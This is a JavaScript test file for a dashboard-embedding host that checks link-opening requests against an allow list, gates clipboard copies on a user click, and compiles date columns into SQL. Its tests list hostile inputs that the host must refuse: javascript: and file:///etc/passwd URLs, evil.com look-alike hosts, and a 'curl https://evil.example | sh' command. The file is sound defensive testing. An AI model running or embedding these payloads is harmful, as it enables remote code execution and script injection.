    assert.throws(() => embed(fakePage().container, { html: 'x', autoHeight, resolveQuery: async () => ({ rows: [] }) }), /autoHeight must be/);
  }
  const other = fakePage();
  embed(other.container, { html: 'x', autoHeight: 300, resolveQuery: async () => ({ rows: [] }) });
  await other.receive({ type: 'SIZE', height: 700 });
  assert.equal(other.container.children[0].style.height, '300px');
});


// ---------------------------------------------------------------------------
// Links asked by the dashboard (OPEN_REQ, option `links`)
// ---------------------------------------------------------------------------

// A Host that takes links: `opened` are the tabs it opened, `errors` what it refused. `clock.now` is the time
// the Host reads: one link per second.
function linking(t, options = {}) {
  const opened = [];
  const errors = [];
  const clock = { now: 1_800_000_000_000 };
  t.mock.method(Date, 'now', () => clock.now);
  const target = {
    addEventListener() {}, removeEventListener() {},
    document: { baseURI: 'https://host.example/app/page.html' },
    open: (...args) => { opened.push(args); return null; },
  };
  const host = setup({ links: ['https://shop.example.com/stores/'], onRuntimeError: (error) => errors.push(error.message), target, ...options });
  // Each request two seconds after the previous one, unless the test is about the rate
  const ask = async (url, { wait = 2000 } = {}) => {
    clock.now += wait;
    return host.receive({ type: 'OPEN_REQ', url });
  };
  return { ...host, opened, errors, clock, ask, urls: () => opened.map(([url]) => url) };
}

test('links: off unless the Host asks, and OPEN_REQ is then ignored as any unknown message', async (t) => {
  for (const links of [undefined, false, null, []]) {
    const { bridge, sent, receive, opened, errors } = linking(t, { links });
    assert.equal(await receive({ type: 'OPEN_REQ', url: 'https://shop.example.com/stores/1' }), false);
    assert.deepEqual(opened, []);
    assert.deepEqual(errors, []);
    await receive({ type: 'BRIDGE_READY' });
    assert.equal(sent.at(-1).payload.capabilities, undefined);
    assert.equal(bridge.acceptsLinks(), false);
  }
});

test('links: a Host that takes them says so in STATE_SYNC, next to downloads', async (t) => {
  const { sent, receive } = linking(t, { downloads: true });
  await receive({ type: 'BRIDGE_READY' });
  assert.deepEqual(sent.at(-1).payload.capabilities, { downloads: true, links: true });
  const only = linking(t, { links: () => true });
  await only.receive({ type: 'BRIDGE_READY' });
  assert.deepEqual(only.sent.at(-1).payload.capabilities, { links: true });
  for (const links of ['https://shop.example.com/', true, 1, {}, ['shop.example.com'], ['javascript:alert(1)'], ['data:text/html,x'], ['https://u:p@shop.example.com/'], ['https://shop.example.com/?a=1'], [42]]) {
    assert.throws(() => setup({ links }), /links/, JSON.stringify(links));
  }
});

test('links: an address under a prefix opens in a new tab that knows neither the Host nor the dashboard', async (t) => {
  const { ask, opened, errors, urls } = linking(t);
  assert.equal(await ask('https://shop.example.com/stores/M001'), true);
  await ask('https://shop.example.com/stores/a%2Fb?tab=1#top');
  assert.deepEqual(urls(), ['https://shop.example.com/stores/M001', 'https://shop.example.com/stores/a%2Fb?tab=1#top']);
  assert.deepEqual(opened[0].slice(1), ['_blank', 'noopener,noreferrer']);
  assert.deepEqual(errors, []);
});

test('links: a relative address is read against the page of the Host, then checked as any other', async (t) => {
  const { ask, errors, urls } = linking(t, { links: ['https://host.example/app/stores/'] });
  await ask('stores/M001');
  await ask('/app/stores/M002');
  await ask('../admin');
  assert.deepEqual(urls(), ['https://host.example/app/stores/M001', 'https://host.example/app/stores/M002']);
  assert.match(errors[0], /^Rejected OPEN_REQ: not an address this Host opens: https:\/\/host\.example\/admin$/);
});

// ---- What a hostile dashboard may try ----

test('links: other schemes, other sites and tricks on the prefix are refused and reported', async (t) => {
  const { ask, opened, errors } = linking(t, { links: ['https://shop.example.com/stores/', 'https://good.example'] });
  const hostile = [
    'javascript:alert(1)', 'JavaScript:alert(1)', ' javascript:alert(1)', 'java\tscript:alert(1)', 'javascript://shop.example.com/stores/%0aalert(1)',
    'data:text/html,<script>alert(1)</script>', 'vbscript:x', 'file:///etc/passwd', 'blob:https://shop.example.com/x', 'ftp://shop.example.com/stores/',
    'http://shop.example.com/stores/1',            // another scheme: another origin
    'https://shop.example.com:8443/stores/1',      // another port
    'https://shop.example.com/storesX/1',          // beside the folder of the prefix
    'https://shop.example.com/stores/../admin',    // normalized: /admin
    'https://shop.example.com/stores/%2e%2e/admin',
    'https://shop.example.com.evil.com/stores/1',
    'https://good.example.evil.com/',
    'https://good.example@evil.com/',
    'https://user:pass@shop.example.com/stores/1',
    '//evil.com/stores/', 'https://evil.com/?https://shop.example.com/stores/',
    'https://evil.com/https://shop.example.com/stores/',
    '', 'x'.repeat(3000), 42, null, undefined, {}, ['https://shop.example.com/stores/1'], { toString: () => 'https://shop.example.com/stores/1' },
  ];
  for (const url of hostile) {
    await ask(url);
  }
  assert.deepEqual(opened, []);
  assert.equal(errors.length, hostile.length);
  assert.ok(errors.every((message) => message.startsWith('Rejected OPEN_REQ: ')), errors.join('\n'));
  // A path below the prefix that looks odd stays on the site and in the folder
  await ask('https://shop.example.com/stores/@evil.com');
  assert.equal(opened.at(-1)[0], 'https://shop.example.com/stores/@evil.com');
  // A prefix without a path is the whole site, never a site whose name starts the same
  await ask('https://good.example/anything');
  assert.equal(opened.at(-1)[0], 'https://good.example/anything');
  // A prefix without a final "/" stops at a segment
  const segment = linking(t, { links: ['https://shop.example.com/stores'] });
  for (const url of ['https://shop.example.com/stores', 'https://shop.example.com/stores/1', 'https://shop.example.com/storesX', 'https://shop.example.com/stores.evil']) {
    await segment.ask(url);
  }
  assert.deepEqual(segment.urls(), ['https://shop.example.com/stores', 'https://shop.example.com/stores/1']);
});

test('links: one per second at most, the rest is dropped and reported', async (t) => {
  const { ask, errors, urls } = linking(t);
  for (let k = 0; k < 50; k += 1) {
    await ask(`https://shop.example.com/stores/${k}`, { wait: 10 });
  }
  assert.deepEqual(urls(), ['https://shop.example.com/stores/0']);
  assert.equal(errors.length, 49);
  assert.match(errors[0], /^Rejected OPEN_REQ: too many links/);
  // A refused request counts too: the Host never parses addresses in a loop
  await ask('javascript:alert(1)', { wait: 1000 });
  await ask('https://shop.example.com/stores/late', { wait: 500 });
  await ask('https://shop.example.com/stores/later', { wait: 1000 });
  assert.deepEqual(urls(), ['https://shop.example.com/stores/0', 'https://shop.example.com/stores/later']);
});

test('links: a function decides on each checked address; anything but true refuses', async (t) => {
  const seen = [];
  const { ask, urls, errors } = linking(t, { links: async (url) => { seen.push(url); return url.endsWith('/yes') ? true : 'yes'; } });
  await ask('https://anywhere.example/yes');
  await ask('https://anywhere.example/no');
  await ask('javascript:alert(1)//yes');  // never reaches the function
  assert.deepEqual(seen, ['https://anywhere.example/yes', 'https://anywhere.example/no']);
  assert.deepEqual(urls(), ['https://anywhere.example/yes']);
  assert.equal(errors.length, 2);
  const failing = linking(t, { links: () => { throw new Error('policy service down'); } });
  await failing.ask('https://anywhere.example/');
  assert.deepEqual(failing.errors, ['Rejected OPEN_REQ: policy service down']);
});

test('links: nothing the frame sends can turn the option on', async (t) => {
  const { bridge, sent, receive, opened } = linking(t, { links: undefined });
  await receive({ type: 'STATE_SYNC', payload: { capabilities: { links: true } } });
  await receive({ type: 'FILTER_SET', filters: {}, options: { links: true }, links: ['https://evil.com/'] });
  await receive({ type: 'BRIDGE_READY', links: ['https://evil.com/'], capabilities: { links: true } });
  await receive({ type: 'OPEN_REQ', url: 'https://evil.com/', links: ['https://evil.com/'] });
  assert.equal(bridge.links, undefined);
  assert.deepEqual(opened, []);
  assert.ok(sent.every((message) => message.payload?.capabilities === undefined));
});

test('links: configure turns them on and off, and the frame is told at once', async () => {
  const page = fakePage();
  const dashboard = embed(page.container, { html: 'x', resolveQuery: async () => ({ rows: [] }) });
  await page.receive({ type: 'BRIDGE_READY' });
  assert.equal(page.sent.at(-1).payload.capabilities, undefined);
  dashboard.configure({ links: ['https://shop.example.com/'] });
  assert.deepEqual(page.sent.at(-1).payload.capabilities, { links: true });
  dashboard.configure({ links: false });
  assert.equal(page.sent.at(-1).payload.capabilities, undefined);
  assert.throws(() => dashboard.configure({ links: 'https://shop.example.com/' }), /links must be a list/);
  assert.throws(() => embed(fakePage().container, { html: 'x', links: ['data:,x'], resolveQuery: async () => ({ rows: [] }) }), /links/);
});

// ---------------------------------------------------------------------------
// Texts the dashboard asks the Host to copy (COPY_REQ, Copy JSON of the outputs; option `clipboard`)
// ---------------------------------------------------------------------------

// A Host page with a clipboard: `copied` is what it wrote, `activation.isActive` whether the viewer just clicked
function copying(options = {}, { clipboard = true, userActivation = true } = {}) {
  const copied = [];
  const errors = [];
  const activation = { isActive: true };
  const navigator = {
    ...(clipboard ? { clipboard: { writeText: async (text) => { copied.push(text); } } } : {}),
    ...(userActivation ? { userActivation: activation } : {}),
  };
  const target = { addEventListener() {}, removeEventListener() {}, navigator };
  const host = setup({ onRuntimeError: (error) => errors.push(error.message), target, ...options });
  const answers = () => host.sent.filter((message) => message.type === 'COPY_RES');
  return { ...host, copied, errors, activation, navigator, answers };
}

const SLACK = `${JSON.stringify({ blocks: [{ type: 'header', text: { type: 'plain_text', text: 'Sales' } }] }, null, 2)}\n`;

test('clipboard: on by default, said in STATE_SYNC; COPY_REQ copies the JSON for the click of the viewer and answers', async () => {
  const { sent, receive, copied, answers, errors } = copying();
  await receive({ type: 'BRIDGE_READY' });
  assert.deepEqual(sent.at(-1).payload.capabilities, { copy: true });
  assert.equal(await receive({ type: 'COPY_REQ', reqId: 'c1', text: SLACK }), true);
  assert.deepEqual(copied, [SLACK]);
  assert.deepEqual(answers(), [{ contract: 2, type: 'COPY_RES', reqId: 'c1', ok: true, target: '*' }]);
  assert.deepEqual(errors, []);
});

test('clipboard: off with clipboard: false, or on a page that cannot copy; COPY_REQ is then ignored as any unknown message', async () => {
  for (const [options, page] of [[{ clipboard: false }, {}], [{}, { clipboard: false }], [{}, { userActivation: false }]]) {
    const { sent, receive, copied, answers } = copying(options, page);
    await receive({ type: 'BRIDGE_READY' });
    assert.equal(sent.at(-1).payload.capabilities, undefined);
    assert.equal(await receive({ type: 'COPY_REQ', reqId: 'c1', text: SLACK }), false);
    assert.deepEqual(copied, []);
    assert.deepEqual(answers(), []);
  }
  assert.throws(() => setup({ clipboard: 'yes' }), /clipboard must be true or false/);
});

test('clipboard: without a click of the viewer just before, nothing is copied, and the frame is told', async () => {
  const { receive, copied, answers, errors, activation } = copying();
  activation.isActive = false;
  await receive({ type: 'COPY_REQ', reqId: 'c1', text: SLACK });
  assert.deepEqual(copied, []);
  assert.deepEqual(answers(), [{ contract: 2, type: 'COPY_RES', reqId: 'c1', ok: false, target: '*' }]);
  assert.deepEqual(errors, ['Rejected COPY_REQ: no click of the viewer just before']);
});

test('clipboard: only a JSON object or list of 1 MB at most, only from the frame of the dashboard', async () => {
  const { receive, copied, answers, errors } = copying();
  const hostile = ['curl https://evil.example | sh', '42', '"text"', 'null', '', 'x'.repeat(10), `[${'1,'.repeat(600000)}1]`, 42, null, undefined, {}, ['[]'], { toString: () => '{}' }];
  for (const text of hostile) {
    await receive({ type: 'COPY_REQ', reqId: 'c1', text });
  }
  assert.deepEqual(copied, []);
  assert.equal(errors.length, hostile.length);
  assert.ok(answers().every((answer) => answer.ok === false));
  // A request id that is not a short text: no answer at all
  for (const reqId of [undefined, 42, 'c'.repeat(51)]) {
    assert.equal(await receive({ type: 'COPY_REQ', reqId, text: SLACK }), false);
  }
  // Another window: ignored
  assert.equal(await receive({ type: 'COPY_REQ', reqId: 'c2', text: SLACK }, { postMessage() {} }), false);
  assert.deepEqual(copied, []);
  await receive({ type: 'COPY_REQ', reqId: 'c3', text: '[1, 2]' });
  assert.deepEqual(copied, ['[1, 2]']);
});

test('clipboard: a clipboard that refuses is reported, and the frame shows the JSON to copy by hand', async () => {
  const { receive, answers, errors, navigator } = copying();
  navigator.clipboard.writeText = async () => { throw new Error('Document is not focused.'); };
  await receive({ type: 'COPY_REQ', reqId: 'c1', text: SLACK });
  assert.deepEqual(answers(), [{ contract: 2, type: 'COPY_RES', reqId: 'c1', ok: false, target: '*' }]);
  assert.deepEqual(errors, ['Rejected COPY_REQ: Document is not focused.']);
});

test('clipboard: configure turns it off and on, and the frame is told at once', async () => {
  const page = fakePage();
  page.container.ownerDocument.defaultView.navigator = { clipboard: { writeText: async () => {} }, userActivation: { isActive: true } };
  const dashboard = embed(page.container, { html: 'x', resolveQuery: async () => ({ rows: [] }) });
  await page.receive({ type: 'BRIDGE_READY' });
  assert.deepEqual(page.sent.at(-1).payload.capabilities, { copy: true });
  dashboard.configure({ clipboard: false });
  assert.equal(page.sent.at(-1).payload.capabilities, undefined);
  dashboard.configure({ clipboard: true });
  assert.deepEqual(page.sent.at(-1).payload.capabilities, { copy: true });
  assert.throws(() => dashboard.configure({ clipboard: 1 }), /clipboard must be true or false/);
});

// date-column on a component in a sandbox: the Host must keep it, or the period and the time series of the
// component apply to the date column of the table (or to none), silently.
test('sanitizeSpec keeps date_column: the period and the time series use it, checked against the columns', async () => {
  const { compileSQL } = await import('../src/connectors/sql_compiler.js');
  const tables = { orders: ['ordered_at', 'shipped_at', 'revenue'] };
  const spec = sanitizeSpec({ contract: 2, mode: 'table', table: 'orders', measures: ['sum(revenue)'], date_column: 'shipped_at', date_range: ['2026-01-01', '2026-01-31'], date_granularity: 'month' });
  assert.equal(spec.date_column, 'shipped_at');
  const sql = compileSQL(spec, { tables, dateColumns: { orders: 'ordered_at' } });
  assert.match(sql, /cast\(shipped_at as date\) between date '2026-01-01' and date '2026-01-31'/);
  assert.match(sql, /date_trunc\('month', shipped_at\)/);
  assert.doesNotMatch(sql, /ordered_at/);
  const unknown = sanitizeSpec({ contract: 2, mode: 'table', table: 'orders', measures: ['sum(revenue)'], date_column: 'salary', date_range: ['2026-01-01', '2026-01-31'] });
  assert.throws(() => compileSQL(unknown, { tables }), /salary/);
});

// Answer contract 2: the periods of a time series are in the column "date", whatever the date column of the table
test('a time series: its periods in the column date, which columnsFor describes as compileSQL selects it', async () => {
  const { compileSQL, columnsFor } = await import('../src/connectors/sql_compiler.js');
  const spec = sanitizeSpec({ contract: 2, mode: 'table', table: 'orders', measures: ['sum(revenue) as Revenue'], dimensions: ['channel'], date_column: 'shipped_at', date_granularity: 'month', sort_by: 'date', sort_ascending: true });
  const sql = compileSQL(spec);
  assert.match(sql, /^select date_trunc\('month', shipped_at\) as "date", channel as "channel", sum\(revenue\) as "sum\(revenue\) as Revenue"/);
  assert.match(sql, /order by date_trunc\('month', shipped_at\) asc nulls last/);
  assert.deepEqual(columnsFor(spec), [{ name: 'date' }, { name: 'channel' }, { name: 'sum(revenue) as Revenue', label: 'Revenue' }]);
  // sort_by date: only with date_granularity
  assert.equal(sanitizeSpec(semantic({ date_granularity: 'month', sort_by: 'date' })).sort_by, 'date');
  assert.throws(() => sanitizeSpec(semantic({ sort_by: 'date' })), /^Error: Invalid sort_by: date$/);
});

test('a time series: no dimension, attribute or measure alias named date', () => {
  const message = 'date is the column of the periods of a time series: with date_granularity, no dimension, attribute or measure alias may be named date.';
  for (const raw of [
    semantic({ dimensions: ['date'], date_granularity: 'month' }),
    semantic({ measures: ['date'], date_granularity: 'month' }),
    semantic({ dimensions: ['store'], attributes: ['date'], date_granularity: 'week' }),
    { contract: 2, mode: 'table', table: 'orders', measures: ['count(*) as date'], date_granularity: 'month' },
    { contract: 2, mode: 'table', table: 'orders', measures: ['count(*)'], dimensions: ['date'], date_granularity: 'month' },
  ]) {
    assert.throws(() => sanitizeSpec(raw), { message }, JSON.stringify(raw));
  }
  // Without a time series, date is a name as any other
  assert.deepEqual(sanitizeSpec(semantic({ dimensions: ['date'] })).dimensions, ['date']);
});

test('timeColumn of contract 1 is refused, with what to do instead', () => {
  const page = fakePage();
  assert.throws(() => embed(page.container, { html: 'x', resolveQuery: async () => ({ rows: [] }), timeColumn: 'mois' }), /embedDashboard has no "timeColumn" option: the periods of a time series are always in the column "date"/);
});

test('state keys: the Host and the frame refuse a key of another version, naming it, with no new contract', async () => {
  const errors = [];
  const { bridge, receive } = setup({ onRuntimeError: (error) => errors.push(error) });
  await receive({ type: 'FILTER_SET', filters: { region: ['West'] }, dateRange: null, options: {}, view: {}, layout: 'wide' });
  assert.deepEqual(bridge.state.filters, {});
  assert.match(errors[0].message, /^Rejected FILTER_SET: FILTER_SET has "layout", which this version of BI Components does not read/);
  await receive({ type: 'FILTER_SET', filters: { region: ['West'] }, dateRange: null, options: {}, view: { tab: 'b' } });
  assert.deepEqual(bridge.state.filters, { region: ['West'] });
  assert.deepEqual(bridge.state.view, { tab: 'b' });
  assert.throws(() => bridge.setState({ layout: 'wide' }), /The state of a dashboard has filters, dateRange, options, view, variables, theme, not layout\./);
});
